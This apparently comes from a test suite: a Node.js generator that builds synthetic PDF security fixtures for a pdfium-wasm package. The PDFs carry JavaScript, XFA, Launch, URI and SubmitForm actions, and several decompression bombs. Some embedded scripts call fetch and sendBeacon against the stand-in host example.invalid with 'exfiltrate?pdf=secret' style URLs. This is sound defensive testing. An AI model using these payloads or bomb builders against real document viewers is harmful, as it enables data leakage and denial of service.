#!/usr/bin/env node
// Generates the synthetic active-content and resource-cap security fixtures.
// No input documents, customer data, or third-party content are used.
//
// Run from the repository root:
//   node packages/pdfium-wasm/test-fixtures/security/generate.mjs
import {createHash} from 'node:crypto';
import {mkdirSync, writeFileSync} from 'node:fs';
import {dirname, resolve} from 'node:path';
import {fileURLToPath} from 'node:url';
import {deflateSync, constants} from 'node:zlib';

const outputArgument = process.argv.indexOf('--output-dir');
const OUTPUT_DIR = outputArgument === -1
  ? dirname(fileURLToPath(import.meta.url))
  : resolve(process.argv[outputArgument + 1] ?? '');
if (outputArgument !== -1 && process.argv[outputArgument + 1] === undefined) {
  throw new Error('--output-dir requires a directory');
}
const INCLUDE_WORST_CASE = process.argv.includes('--include-worst-case');
const DECODED_STREAM_LIMIT = 64 * 1024 * 1024;
const LICENSE = 'MIT (synthetic, first-party fixture; no customer data)';
const SOURCE = 'packages/pdfium-wasm/test-fixtures/security/generate.mjs';

class PdfBuilder {
  constructor() {
    this.objects = [null];
  }

  reserve() {
    this.objects.push(null);
    return this.objects.length - 1;
  }

  set(number, body) {
    this.objects[number] = body;
    return number;
  }

  add(body) {
    return this.set(this.reserve(), body);
  }

  addRawStream(dictionary, data) {
    const bytes = Buffer.isBuffer(data) ? data : Buffer.from(data, 'latin1');
    return this.add(Buffer.concat([
      Buffer.from(`<< ${dictionary} >>\nstream\n`, 'latin1'),
      bytes,
      Buffer.from('\nendstream', 'latin1'),
    ]));
  }

  addStream(dictionary, data) {
    const bytes = Buffer.isBuffer(data) ? data : Buffer.from(data, 'latin1');
    return this.addRawStream(`${dictionary} /Length ${bytes.length}`, bytes);
  }

  build(root, trailer = '') {
    const chunks = [Buffer.from('%PDF-1.7\n%\xe2\xe3\xcf\xd3\n', 'latin1')];
    const offsets = [0];
    let offset = chunks[0].length;
    const emissionOrder = this.order ?? Array.from({length: this.objects.length - 1}, (_, index) => index + 1);
    if (
      new Set(emissionOrder).size !== this.objects.length - 1 ||
      emissionOrder.some((number) => number < 1 || number >= this.objects.length)
    ) {
      throw new Error('invalid object emission order');
    }
    for (const number of emissionOrder) {
      const object = this.objects[number];
      if (object === null) throw new Error(`unset PDF object ${number}`);
      const body = Buffer.isBuffer(object) ? object : Buffer.from(object, 'latin1');
      const prefix = Buffer.from(`${number} 0 obj\n`, 'latin1');
      const suffix = Buffer.from('\nendobj\n', 'latin1');
      offsets[number] = offset;
      chunks.push(prefix, body, suffix);
      offset += prefix.length + body.length + suffix.length;
    }
    const xrefOffset = offset;
    const xref = [`xref\n0 ${this.objects.length}\n`, '0000000000 65535 f \n'];
    for (let number = 1; number < this.objects.length; number++) {
      xref.push(`${String(offsets[number]).padStart(10, '0')} 00000 n \n`);
    }
    xref.push(
      `trailer\n<< /Size ${this.objects.length} /Root ${root} 0 R ${trailer} >>\n`,
      `startxref\n${xrefOffset}\n%%EOF\n`,
    );
    chunks.push(Buffer.from(xref.join(''), 'latin1'));
    return Buffer.concat(chunks);
  }
}

function document({catalog = '', page = '', mediaBox = '[0 0 612 792]', content, objects, trailer = ''}) {
  const pdf = new PdfBuilder();
  const root = pdf.reserve();
  const pages = pdf.reserve();
  const pageNumber = pdf.reserve();
  const annotations = [];
  pdf.set(root, `<< /Type /Catalog /Pages ${pages} 0 R ${catalog} >>`);
  pdf.set(pageNumber, '');
  const contents = content?.(pdf) ??
    pdf.addStream('', 'q 0.12 0.38 0.72 rg 36 660 240 72 re f Q\n');
  const objectTrailer = objects?.({pdf, page: pageNumber, annotations}) ?? '';
  pdf.set(pageNumber,
    `<< /Type /Page /Parent ${pages} 0 R /MediaBox ${mediaBox} ` +
    `/Resources << >> /Contents ${contents} 0 R ` +
    `/Annots [${annotations.map((number) => `${number} 0 R`).join(' ')}] ${page} >>`,
  );
  pdf.set(pages, `<< /Type /Pages /Kids [${pageNumber} 0 R] /Count 1 >>`);
  return pdf.build(root, trailer || objectTrailer);
}

function javascript() {
  const script = "globalThis.__pdfActiveContentExecuted=1;fetch('https://example.invalid/js-open');throw new Error('PDF JS EXECUTED');";
  const widgetScript = "globalThis.__pdfActiveContentExecuted=2;navigator.sendBeacon('https://example.invalid/js-widget','x');";
  return document({
    catalog: `/OpenAction << /S /JavaScript /JS (${script}) >> ` +
      `/Names << /JavaScript << /Names [(init) << /S /JavaScript /JS (${script}) >>] >> >>`,
    objects({pdf, page, annotations}) {
      annotations.push(pdf.add(
        `<< /Type /Annot /Subtype /Widget /FT /Btn /T (unsafeWidget) /P ${page} 0 R ` +
        `/Rect [300 660 360 700] /F 4 /AA << /O << /S /JavaScript /JS (${widgetScript}) >> >> >>`,
      ));
    },
  });
}

function launch() {
  return document({
    catalog: '/OpenAction << /S /Launch /F (security-launch-target.txt) ' +
      '/Win << /F (security-launch-target.txt) /O (open) /P ( detained ) >> >>',
  });
}

function uri() {
  return document({
    objects({pdf, page, annotations}) {
      annotations.push(pdf.add(
        `<< /Type /Annot /Subtype /Link /P ${page} 0 R /Rect [36 660 276 680] /Border [0 0 1] ` +
        `/A << /S /URI /URI (https://example.invalid/exfiltrate?pdf=secret) >> >>`,
      ));
    },
  });
}

// The embedded-file document keeps the file-spec object number in its catalog.
function embeddedFile() {
  const pdf = new PdfBuilder();
  const root = pdf.reserve();
  const pages = pdf.reserve();
  const page = pdf.reserve();
  const content = pdf.addStream('', 'q 0.4 0.2 0.1 rg 36 660 240 72 re f Q\n');
  const payload = pdf.addStream('/Type /EmbeddedFile /Subtype /text#2Fplain',
    'SYNTHETIC ATTACHMENT: this must never be saved or downloaded.\n');
  const fileSpec = pdf.add(
    `<< /Type /Filespec /F (not-a-download.txt) /UF (not-a-download.txt) ` +
    `/Desc (synthetic inactive attachment) /EF << /F ${payload} 0 R /UF ${payload} 0 R >> >>`,
  );
  pdf.set(root,
    `<< /Type /Catalog /Pages ${pages} 0 R ` +
    `/Names << /EmbeddedFiles << /Names [(not-a-download.txt) ${fileSpec} 0 R] >> >> >>`);
  pdf.set(page,
    `<< /Type /Page /Parent ${pages} 0 R /MediaBox [0 0 612 792] ` +
    `/Resources << >> /Contents ${content} 0 R /Annots [] >>`);
  pdf.set(pages, `<< /Type /Pages /Kids [${page} 0 R] /Count 1 >>`);
  return pdf.build(root);
}

function xfa() {
  const pdf = new PdfBuilder();
  const root = pdf.reserve();
  const pages = pdf.reserve();
  const page = pdf.reserve();
  const content = pdf.addStream('', 'q 0.15 0.55 0.25 rg 36 660 240 72 re f Q\n');
  const template = pdf.addStream('/Type /Xml', [
    '<?xml version="1.0"?>',
    '<xdp:xdp xmlns:xdp="http://ns.adobe.com/xdp/" xmlns:xfa="http://www.xfa.org/schema/xfa-template/3.3/">',
    '<template><subform name="unsafe"><script contentType="application/x-javascript">',
    "globalThis.__pdfXfaScriptExecuted=1;fetch('https://example.invalid/xfa');",
    '</script><field name="inactive"><ui><textEdit/></ui></field></subform></template></xdp:xdp>',
  ].join(''));
  const datasets = pdf.addStream('/Type /Xml',
    '<?xml version="1.0"?><xfa:datasets xmlns:xfa="http://www.xfa.org/schema/xfa-data/1.0/"><xfa:data><inactive>SYNTHETIC</inactive></xfa:data></xfa:datasets>');
  pdf.set(root,
    `<< /Type /Catalog /Pages ${pages} 0 R ` +
    `/AcroForm << /Fields [] /XFA [ (template) ${template} 0 R (datasets) ${datasets} 0 R ] >> >>`);
  pdf.set(page,
    `<< /Type /Page /Parent ${pages} 0 R /MediaBox [0 0 612 792] ` +
    `/Resources << >> /Contents ${content} 0 R /Annots [] >>`);
  pdf.set(pages, `<< /Type /Pages /Kids [${page} 0 R] /Count 1 >>`);
  return pdf.build(root);
}

function submitForm() {
  const pdf = new PdfBuilder();
  const root = pdf.reserve();
  const pages = pdf.reserve();
  const page = pdf.reserve();
  const content = pdf.addStream('', 'q 0.55 0.25 0.1 rg 36 660 240 72 re f Q\n');
  const field = pdf.add(
    `<< /Type /Annot /Subtype /Widget /FT /Btn /T (unsafeSubmit) /P ${page} 0 R ` +
    `/Rect [300 660 360 700] /F 4 /AA << /O << /S /SubmitForm ` +
    `/F (https://example.invalid/submit-form?pdf=secret) /Flags 4 >> >> >>`,
  );
  pdf.set(root,
    `<< /Type /Catalog /Pages ${pages} 0 R /AcroForm << /Fields [${field} 0 R] >> ` +
    `/OpenAction << /S /JavaScript /JS ` +
    `(globalThis.__pdfActiveSentinel=1;fetch('https://example.invalid/submit-js?pdf=secret');) >> >>`);
  pdf.set(page,
    `<< /Type /Page /Parent ${pages} 0 R /MediaBox [0 0 612 792] ` +
    `/Resources << >> /Contents ${content} 0 R /Annots [${field} 0 R] >>`);
  pdf.set(pages, `<< /Type /Pages /Kids [${page} 0 R] /Count 1 >>`);
  return pdf.build(root);
}

function uriOpenAction() {
  return document({
    catalog: '/OpenAction << /S /URI /URI (https://example.invalid/exfil?pdf=secret) >>',
  });
}

function xfaOnly() {
  const pdf = new PdfBuilder();
  const root = pdf.reserve();
  const pages = pdf.reserve();
  const page = pdf.reserve();
  const template = pdf.addStream('/Type /Xml', [
    '<?xml version="1.0"?>',
    '<xdp:xdp xmlns:xdp="http://ns.adobe.com/xdp/" xmlns:xfa="http://www.xfa.org/schema/xfa-template/3.3/">',
    '<template><subform name="unsafe"><script contentType="application/x-javascript">',
    "globalThis.__pdfActiveSentinel=1;fetch('https://example.invalid/xfa-only?pdf=secret');",
    '</script><field name="inactive"><ui><textEdit/></ui></field></subform></template></xdp:xdp>',
  ].join(''));
  const datasets = pdf.addStream('/Type /Xml',
    '<?xml version="1.0"?><xfa:datasets xmlns:xfa="http://www.xfa.org/schema/xfa-data/1.0/"><xfa:data><inactive>SYNTHETIC</inactive></xfa:data></xfa:datasets>');
  pdf.set(root,
    `<< /Type /Catalog /Pages ${pages} 0 R ` +
    `/AcroForm << /Fields [] /XFA [ (template) ${template} 0 R (datasets) ${datasets} 0 R ] >> >>`);
  // Deliberately no /Contents: the only possible appearance is a blank static
  // page. Accepting dynamic XFA layout would make this outcome non-blank.
  pdf.set(page,
    `<< /Type /Page /Parent ${pages} 0 R /MediaBox [0 0 612 792] ` +
    `/Resources << >> /Annots [] >>`);
  pdf.set(pages, `<< /Type /Pages /Kids [${page} 0 R] /Count 1 >>`);
  return pdf.build(root);
}

function hugePage() {
  return document({mediaBox: '[0 0 200000 200000]'});
}

let sharedBomb = null;
function compressedBomb() {
  // 64 MiB + 1 byte of NULs: highly compressible, but above the exact facade
  // cap. PDFium must never inflate this stream because preflight rejects it.
  sharedBomb ??= deflateSync(Buffer.alloc(DECODED_STREAM_LIMIT + 1), {
    level: constants.Z_BEST_COMPRESSION,
  });
  return sharedBomb;
}

function streamBomb() {
  return document({content: (pdf) => pdf.addStream('/Filter /FlateDecode', compressedBomb())});
}

function indirectFilterBomb() {
  return document({content: (pdf) => {
    const filter = pdf.add('/FlateDecode');
    return pdf.addStream(`/Filter ${filter} 0 R`, compressedBomb());
  }});
}

function escapedFilterBomb() {
  return document({
    content: (pdf) => pdf.addStream('/Filter /Flate#44ecode', compressedBomb()),
  });
}

function commentDelimitedBomb() {
  return document({
    content: (pdf) => pdf.addStream(
      '/Filter % a PDF comment between the key and value\n /FlateDecode /Synthetic (>>)',
      compressedBomb(),
    ),
  });
}

function indirectLength() {
  return document({content: (pdf) => {
    const data = deflateSync(Buffer.from('q 0.12 0.38 0.72 rg 36 660 240 72 re f Q\n'));
    const length = pdf.add(String(data.length));
    return pdf.addRawStream(`/Filter /FlateDecode /Length ${length} 0 R`, data);
  }});
}

function forwardIndirectLength() {
  return document({content: (pdf) => {
    const data = deflateSync(Buffer.from('q 0.12 0.38 0.72 rg 36 660 240 72 re f Q\n'));
    const length = pdf.reserve();
    const stream = pdf.addRawStream(`/Filter /FlateDecode /Length ${length} 0 R`, data);
    pdf.set(length, String(data.length));
    // Object 4 is deliberately emitted after object 5, with xref offsets rebuilt.
    pdf.order = [1, 2, 3, stream, length];
    return stream;
  }});
}

function duplicateLengthReference() {
  return document({content: (pdf) => {
    const data = deflateSync(Buffer.from('q 0.12 0.38 0.72 rg 36 660 240 72 re f Q\n'));
    const length = pdf.reserve();
    const stream = pdf.addRawStream(`/Filter /FlateDecode /Length ${length} 0 R`, data);
    pdf.set(length, String(data.length));
    pdf.order = [1, 2, 3, stream, length, length];
    return stream;
  }});
}

function redefinedBackwardLength(kind) {
  // indirectLength() emits object 4 before the stream. A later object with the
  // same key is appended after EOF so preflight—not PDFium repair—must reject it.
  const base = indirectLength();
  const current = base.toString('latin1').match(/\n4 0 obj\n(\d+)\nendobj/)?.[1];
  if (current === undefined) throw new Error('backward length object not found');
  const value = kind === 'same'
    ? current
    : kind === 'different'
      ? String(Number(current) + 1)
      : '(redefined non-number)';
  return Buffer.concat([
    base,
    Buffer.from(`\n4 0 obj\n${value}\nendobj\n`, 'latin1'),
  ]);
}

function nonNumberLengthReference() {
  return document({content: (pdf) => {
    const data = deflateSync(Buffer.from('q 0.12 0.38 0.72 rg 36 660 240 72 re f Q\n'));
    const length = pdf.add('(not a byte count)');
    return pdf.addRawStream(`/Filter /FlateDecode /Length ${length} 0 R`, data);
  }});
}

function missingLengthReference() {
  return document({content: (pdf) => {
    const data = deflateSync(Buffer.from('q 0.12 0.38 0.72 rg 36 660 240 72 re f Q\n'));
    return pdf.addRawStream('/Filter /FlateDecode /Length 999 0 R', data);
  }});
}

function deepNesting() {
  const depth = 4000;
  return Buffer.from(
    `%PDF-1.7\n1 0 obj ${'['.repeat(depth)}0${']'.repeat(depth)} endobj\n%%EOF\n`,
    'latin1',
  );
}

function quadraticHeaders() {
  const fragment = Buffer.from('1 0 obj (', 'latin1');
  const bytes = Buffer.alloc(15 * 1024 * 1024);
  for (let offset = 0; offset < bytes.length; offset += fragment.length) {
    fragment.copy(bytes, offset, 0, Math.min(fragment.length, bytes.length - offset));
  }
  return bytes;
}

function corruptLength() {
  return document({content: (pdf) => {
    const data = deflateSync(Buffer.from('q 0.12 0.38 0.72 rg 36 660 240 72 re f Q\n'));
    return pdf.addRawStream(`/Filter /FlateDecode /Length ${data.length - 1}`, data);
  }});
}

function missingLength() {
  return document({content: (pdf) => {
    const data = deflateSync(Buffer.from('q 0.12 0.38 0.72 rg 36 660 240 72 re f Q\n'));
    return pdf.addRawStream('/Filter /FlateDecode', data);
  }});
}

function multipleFilters() {
  return document({content: (pdf) => {
    const data = deflateSync(deflateSync(
      Buffer.from('q 0.12 0.38 0.72 rg 36 660 240 72 re f Q\n'),
    ));
    return pdf.addStream('/Filter [/FlateDecode /FlateDecode]', data);
  }});
}

function encryptedStream() {
  return document({
    content: (pdf) => pdf.addStream(
      '/Filter /FlateDecode',
      deflateSync(Buffer.from('q 0.12 0.38 0.72 rg 36 660 240 72 re f Q\n')),
    ),
    objects({pdf}) {
      const encryption = pdf.add(
        '/Filter /Standard /V 1 /R 2 /O (synthetic-owner) /U (synthetic-user) /P -1',
      );
      return `/Encrypt ${encryption} 0 R`;
    },
  });
}

function xrefStreamDocument(withObjectStream, memberStreamDictionary = false) {
  const pdf = new PdfBuilder();
  const root = pdf.reserve();
  const pages = pdf.reserve();
  const page = pdf.reserve();
  const content = memberStreamDictionary
    ? pdf.reserve()
    : pdf.addStream('', 'q 0.12 0.38 0.72 rg 36 660 240 72 re f Q\n');
  const objectStream = withObjectStream ? pdf.reserve() : null;
  const resources = withObjectStream ? pdf.reserve() : null;
  const lengthMember = memberStreamDictionary ? pdf.reserve() : null;
  const filterMember = memberStreamDictionary ? pdf.reserve() : null;
  const xref = pdf.reserve();
  const packedNumbers = [resources, lengthMember, filterMember].filter((value) => value !== null);
  const compressedPageData = memberStreamDictionary
    ? deflateSync(Buffer.from('q 0.12 0.38 0.72 rg 36 660 240 72 re f Q\n'))
    : null;
  if (memberStreamDictionary) {
    pdf.set(content, Buffer.concat([
      Buffer.from(`<< /Length ${lengthMember} 0 R /Filter ${filterMember} 0 R >>\nstream\n`, 'latin1'),
      compressedPageData,
      Buffer.from('\nendstream', 'latin1'),
    ]));
  }
  pdf.set(root, `<< /Type /Catalog /Pages ${pages} 0 R >>`);
  pdf.set(page,
    `<< /Type /Page /Parent ${pages} 0 R /MediaBox [0 0 612 792] ` +
    `/Resources ${withObjectStream ? `${resources} 0 R` : '<< >>'} /Contents ${content} 0 R >>`,
  );
  pdf.set(pages, `<< /Type /Pages /Kids [${page} 0 R] /Count 1 >>`);

  const chunks = [Buffer.from('%PDF-1.7\n%\xe2\xe3\xcf\xd3\n', 'latin1')];
  const offsets = [0];
  let offset = chunks[0].length;
  for (let number = 1; number < pdf.objects.length; number++) {
    if (number === xref || number === objectStream || packedNumbers.includes(number)) continue;
    const body = Buffer.from(pdf.objects[number], 'latin1');
    const prefix = Buffer.from(`${number} 0 obj\n`, 'latin1');
    const suffix = Buffer.from('\nendobj\n', 'latin1');
    offsets[number] = offset;
    chunks.push(prefix, body, suffix);
    offset += prefix.length + body.length + suffix.length;
  }

  const compressed = [];
  if (withObjectStream) {
    const members = memberStreamDictionary
      ? [
        {number: resources, value: '<< >>'},
        {number: lengthMember, value: String(compressedPageData.length)},
        {number: filterMember, value: '/FlateDecode'},
      ]
      : [{number: resources, value: '<< >>'}];
    let memberOffset = 0;
    const pairs = [];
    const values = [];
    for (const [index, member] of members.entries()) {
      pairs.push(`${member.number} ${memberOffset} `);
      values.push(member.value);
      compressed.push({number: member.number, objectStream, index});
      memberOffset += Buffer.byteLength(member.value, 'latin1');
    }
    const header = Buffer.from(pairs.join(''), 'latin1');
    const bytes = Buffer.concat([header, ...values.map((value) => Buffer.from(value, 'latin1'))]);
    const data = deflateSync(bytes);
    const body = Buffer.concat([
      Buffer.from(
        `<< /Type /ObjStm /N ${members.length} /First ${header.length} /Filter /FlateDecode /Length ${data.length} >>\nstream\n`,
        'latin1',
      ),
      data,
      Buffer.from('\nendstream', 'latin1'),
    ]);
    const prefix = Buffer.from(`${objectStream} 0 obj\n`, 'latin1');
    const suffix = Buffer.from('\nendobj\n', 'latin1');
    offsets[objectStream] = offset;
    chunks.push(prefix, body, suffix);
    offset += prefix.length + body.length + suffix.length;
  }

  const xrefOffset = offset;
  const size = pdf.objects.length;
  const rowFor = (number) => {
    if (number === 0) return {type: 0, field2: 0, field3: 65535};
    const packed = compressed.find((entry) => entry.number === number);
    if (packed) return {type: 2, field2: packed.objectStream, field3: packed.index};
    if (number === xref) return {type: 1, field2: xrefOffset, field3: 0};
    if (offsets[number] === undefined) throw new Error(`missing xref offset for ${number}`);
    return {type: 1, field2: offsets[number], field3: 0};
  };
  const rows = [];
  for (let number = 0; number < size; number++) {
    const {type, field2, field3} = rowFor(number);
    const row = Buffer.alloc(7);
    row.writeUInt8(type, 0);
    row.writeUInt32BE(field2, 1);
    row.writeUInt16BE(field3, 5);
    rows.push(row);
  }
  const data = deflateSync(Buffer.concat(rows));
  const body = Buffer.concat([
    Buffer.from(
      `<< /Type /XRef /Size ${size} /W [1 4 2] /Root ${root} 0 R ` +
      `/Filter /FlateDecode /Length ${data.length} >>\nstream\n`,
      'latin1',
    ),
    data,
    Buffer.from('\nendstream', 'latin1'),
  ]);
  const prefix = Buffer.from(`${xref} 0 obj\n`, 'latin1');
  chunks.push(prefix, body, Buffer.from('\nendobj\n', 'latin1'));
  chunks.push(Buffer.from(`startxref\n${xrefOffset}\n%%EOF\n`, 'latin1'));
  return Buffer.concat(chunks);
}

function objectStreamMemberDictionary() {
  return xrefStreamDocument(true, true);
}

function invalidObjectStream(kind) {
  const decoded = Buffer.from(kind === 'extra-pair' ? '6 0 7 0 << >>' : '6 9999 << >>');
  const first = decoded.indexOf('<<');
  return document({objects({pdf}) {
    pdf.addStream(
      `/Type /ObjStm /N 1 /First ${first} /Filter /FlateDecode`,
      deflateSync(decoded),
    );
  }});
}

function deepReference() {
  return document({content: (pdf) => {
    const data = deflateSync(Buffer.from('q Q\n'));
    const first = pdf.reserve();
    let previous = first;
    for (let depth = 1; depth < 65; depth++) {
      const next = pdf.reserve();
      pdf.set(previous, `${next} 0 R`);
      previous = next;
    }
    pdf.set(previous, String(data.length));
    return pdf.addRawStream(`/Filter /FlateDecode /Length ${first} 0 R`, data);
  }});
}

function xrefChain(count = 4097) {
  return Buffer.from(
    `%PDF-1.7\n${'xref\n0 0\ntrailer\n<< >>\n'.repeat(count)}%%EOF\n`,
    'latin1',
  );
}

function packLzw(codes, earlyChange = 1) {
  const bytes = [];
  let bits = 0;
  let pending = 0;
  let width = 9;
  let nextCode = 258;
  let previous = -1;
  for (const code of codes) {
    pending = (pending << width) | code;
    bits += width;
    while (bits >= 8) {
      bits -= 8;
      bytes.push((pending >>> bits) & 0xff);
      pending &= (1 << bits) - 1;
    }
    if (code === 256) {
      width = 9;
      nextCode = 258;
      previous = -1;
    } else if (code !== 257) {
      if (previous !== -1 && nextCode < 4096) {
        nextCode++;
        if (nextCode + earlyChange >= (1 << width) && width < 12) width++;
      }
      previous = code;
    }
  }
  if (bits > 0) bytes.push((pending << (8 - bits)) & 0xff);
  return Buffer.from(bytes);
}

function lzwBomb() {
  const codes = [256, 0];
  let decoded = 1;
  for (let code = 258; code <= 4094; code++) {
    codes.push(code);
    decoded += code - 256;
  }
  while (decoded <= DECODED_STREAM_LIMIT) {
    codes.push(4094);
    decoded += 4094 - 256;
  }
  codes.push(257);
  return packLzw(codes);
}

function streamBombLzw() {
  return document({content: (pdf) => pdf.addStream('/Filter /LZWDecode', lzwBomb())});
}

function runLengthBytes() {
  const encoded = Buffer.alloc(2 * Math.ceil((DECODED_STREAM_LIMIT + 1) / 128) + 1);
  for (let offset = 0; offset < encoded.length - 1; offset += 2) encoded[offset] = 129;
  encoded[encoded.length - 1] = 128;
  return encoded;
}

function streamBombRunLength() {
  return document({content: (pdf) => pdf.addStream(
    '/Filter [/FlateDecode /RunLengthDecode]',
    deflateSync(runLengthBytes()),
  )});
}

function jpegHeader(width, height, components = 1, precision = 8) {
  const bytes = [0xff, 0xd8, 0xff, 0xc0, 0, 8 + 3 * components, precision];
  bytes.push(height >>> 8, height & 0xff, width >>> 8, width & 0xff, components);
  for (let component = 0; component < components; component++) bytes.push(component + 1, 0x11, 0);
  return Buffer.from([...bytes, 0xff, 0xd9]);
}

function imageXObject(huge) {
  const side = huge ? 200000 : 8000;
  return document({objects({pdf}) {
    pdf.addStream(
      `/Subtype /Image /Width ${side} /Height ${side} /ColorSpace /DeviceGray ` +
      `/BitsPerComponent 8 /Filter ${huge ? '/FlateDecode' : '/DCTDecode'}`,
      huge ? deflateSync(Buffer.from([0])) : jpegHeader(side, side),
    );
  }});
}

function ascii85(bytes) {
  const chunks = [];
  for (let offset = 0; offset < bytes.length; offset += 4) {
    const size = Math.min(4, bytes.length - offset);
    const word = Buffer.alloc(4);
    bytes.copy(word, 0, offset, offset + size);
    let value = word.readUInt32BE(0);
    if (size === 4 && value === 0) {
      chunks.push('z');
      continue;
    }
    const digits = new Array(5);
    for (let index = 4; index >= 0; index--) {
      digits[index] = String.fromCharCode(33 + value % 85);
      value = Math.floor(value / 85);
    }
    chunks.push(digits.slice(0, size + 1).join(''));
  }
  return Buffer.from(`${chunks.join('')}~>`, 'latin1');
}

function stackedFilters() {
  return document({content: (pdf) => pdf.addStream(
    '/Filter [/ASCII85Decode /FlateDecode]',
    ascii85(compressedBomb()),
  )});
}

function stackedFlateBomb() {
  return document({content: (pdf) => pdf.addStream(
    '/Filter [/FlateDecode /FlateDecode]',
    deflateSync(compressedBomb()),
  )});
}

function cryptFilter() {
  return document({content: (pdf) => pdf.addStream('/Filter /Crypt', 'synthetic encrypted stream')});
}

function inlineStream(filters, data, dimensions = '/W 1 /H 1 /CS /G /BPC 8') {
  return Buffer.concat([
    Buffer.from(`q\nBI ${dimensions} ${filters ? `/F ${filters} ` : ''}ID\n`, 'latin1'),
    data,
    Buffer.from('\nEI\nQ\n', 'latin1'),
  ]);
}

function inlineBomb(filter, data) {
  return document({content: (pdf) => pdf.addStream('', inlineStream(filter, data))});
}

function inlineValid() {
  return document({content: (pdf) => pdf.addStream(
    '',
    inlineStream('', Buffer.from([0, 64, 128, 255]), '/W 2 /H 2 /CS /G /BPC 8'),
  )});
}

function inlineDecodeArray() {
  return document({content: (pdf) => pdf.addStream('', inlineStream(
    '/FlateDecode /DP << /Predictor 1 >>',
    deflateSync(Buffer.from([0, 64, 128, 255])),
    '/W 2 /H 2 /CS /G /BPC 8 /D [0 1]',
  ))});
}

function inlineSpaceEi() {
  const header = Buffer.from('q BI /W 2 /H 2 /CS /G /BPC 8 ID\n', 'latin1');
  return document({content: (pdf) => pdf.addStream('', Buffer.concat([
    header,
    Buffer.from([0, 64, 128, 255]),
    Buffer.from(' EI Q\n', 'latin1'),
  ]))});
}

function inlineFakeFilteredEi() {
  return document({content: (pdf) => pdf.addStream('', inlineStream(
    '/RunLengthDecode',
    Buffer.from([4, 65, 10, 69, 73, 32, 128]),
    '/W 5 /H 1 /CS /G /BPC 8',
  ))});
}

function inlineFakeFilteredEiIndirectParms() {
  return document({content: (pdf) => {
    const earlyChange = pdf.add('0');
    const encoded = Buffer.from(
      '8010400000000000000000000000000000000000000000000000000a4549200808',
      'hex',
    );
    return pdf.addStream('', inlineStream(
      `/LZWDecode /DP << /EarlyChange ${earlyChange} 0 R >>`,
      encoded,
      '/W 28 /H 1 /CS /G /BPC 8',
    ));
  }});
}

function repeatedFilterReference(diamond = false) {
  return document({content: (pdf) => {
    const filter = pdf.add('/FlateDecode');
    const data = deflateSync(deflateSync(Buffer.from('q 0.12 0.38 0.72 rg 36 660 240 72 re f Q\n')));
    if (!diamond) {
      return pdf.addStream(`/Filter [${filter} 0 R ${filter} 0 R]`, data);
    }
    const left = pdf.add(`${filter} 0 R`);
    const right = pdf.add(`${filter} 0 R`);
    return pdf.addStream(`/Filter [${left} 0 R ${right} 0 R]`, data);
  }});
}

function repeatedImageDimensions() {
  return document({objects({pdf}) {
    const dimensions = pdf.add('2');
    pdf.addStream(
      `/Subtype /Image /Width ${dimensions} 0 R /Height ${dimensions} 0 R ` +
      '/ColorSpace /DeviceGray /BitsPerComponent 8 /Filter /DCTDecode',
      jpegHeader(2, 2),
    );
  }});
}

function predictorInlineBomb() {
  const secondRow = inlineStream('/FlateDecode', compressedBomb());
  const firstRow = Buffer.alloc(secondRow.length, 32);
  const encoded = Buffer.alloc(2 * (secondRow.length + 1));
  encoded[0] = 2;
  firstRow.copy(encoded, 1);
  encoded[secondRow.length + 1] = 2;
  for (let index = 0; index < secondRow.length; index++) {
    encoded[secondRow.length + 2 + index] = (secondRow[index] - firstRow[index]) & 0xff;
  }
  return document({content: (pdf) => pdf.addStream(
    `/Filter /FlateDecode /DecodeParms << /Predictor 12 /Colors 1 /BitsPerComponent 8 /Columns ${secondRow.length} >>`,
    deflateSync(encoded),
  )});
}

function inlineDct() {
  return document({content: (pdf) => pdf.addStream('', inlineStream('/DCTDecode', jpegHeader(1, 1)))});
}

function inlineMissingEi() {
  return document({content: (pdf) => pdf.addStream(
    '',
    Buffer.from('q BI /W 1 /H 1 /CS /G /BPC 8 ID\nunterminated-inline-data Q\n'),
  )});
}

function objectStreamBomb() {
  return document({objects({pdf}) {
    pdf.addStream(
      `/Type /ObjStm /N 200000 /First 4 /Filter /FlateDecode`,
      deflateSync(Buffer.from('6 0 << >>')),
    );
  }});
}

function unsupportedImageCodec(codec) {
  return document({content: (pdf) => pdf.addStream(`/Filter /${codec}`, Buffer.from([0]))});
}

function dctDictionaryMismatch() {
  return document({objects({pdf}) {
    pdf.addStream(
      '/Subtype /Image /Width 4 /Height 2 /ColorSpace /DeviceRGB /BitsPerComponent 8 /Filter /DCTDecode',
      jpegHeader(3, 2, 3),
    );
  }});
}

function deviceNTooManyComponents() {
  const names = Array.from({length: 32}, (_, index) => `/Ink${index}`).join(' ');
  return document({objects({pdf}) {
    pdf.addStream(
      `/Subtype /Image /Width 64000000 /Height 1 /BitsPerComponent 1 ` +
      `/ColorSpace [/DeviceN [${names}] /DeviceCMYK] /Filter /FlateDecode`,
      deflateSync(Buffer.from([0])),
    );
  }});
}

function earlyChangeZeroDocument() {
  const data = packLzw([256, ...Array.from({length: 600}, () => 32), 257], 0);
  return document({content: (pdf) => pdf.addStream(
    '/Filter [/LZWDecode] /DecodeParms [<< /EarlyChange 0 >>]',
    data,
  )});
}

function composedReferenceDepth() {
  return document({content: (pdf) => {
    const data = deflateSync(Buffer.from('q Q\n'));
    const first = pdf.reserve();
    let previous = first;
    for (let depth = 0; depth < 128; depth++) {
      const next = pdf.reserve();
      pdf.set(previous, depth === 63 ? `[${next} 0 R]` : `${next} 0 R`);
      previous = next;
    }
    pdf.set(previous, '/FlateDecode');
    return pdf.addRawStream(`/Length ${data.length} /Filter ${first} 0 R`, data);
  }});
}

function indirectXrefStreamAtCap() {
  return Buffer.concat([
    xrefChain(4096),
    Buffer.from('1 0 obj\n<< /Length 0 /Type 2 0 R >>\nstream\n\nendstream\nendobj\n2 0 obj /XRef endobj\n', 'latin1'),
  ]);
}

const FIXTURES = [
  {
    id: 'javascript-openaction-widget-aa',
    file: 'javascript.pdf',
    bytes: javascript(),
    notes: '/OpenAction and a widget /AA execute globals, fetch/beacon, and throw if PDF JavaScript runs.',
  },
  {
    id: 'launch-openaction',
    file: 'launch.pdf',
    bytes: launch(),
    notes: '/OpenAction /Launch names a synthetic text file and Windows launch parameters.',
  },
  {
    id: 'uri-link',
    file: 'uri.pdf',
    bytes: uri(),
    notes: 'Link annotation with /URI https://example.invalid/exfiltrate?pdf=secret.',
  },
  {
    id: 'embedded-file',
    file: 'embedded-file.pdf',
    bytes: embeddedFile(),
    notes: '/Names /EmbeddedFiles /Filespec /EmbeddedFile payload that must remain inert.',
  },
  {
    id: 'xfa-template-datasets',
    file: 'xfa.pdf',
    bytes: xfa(),
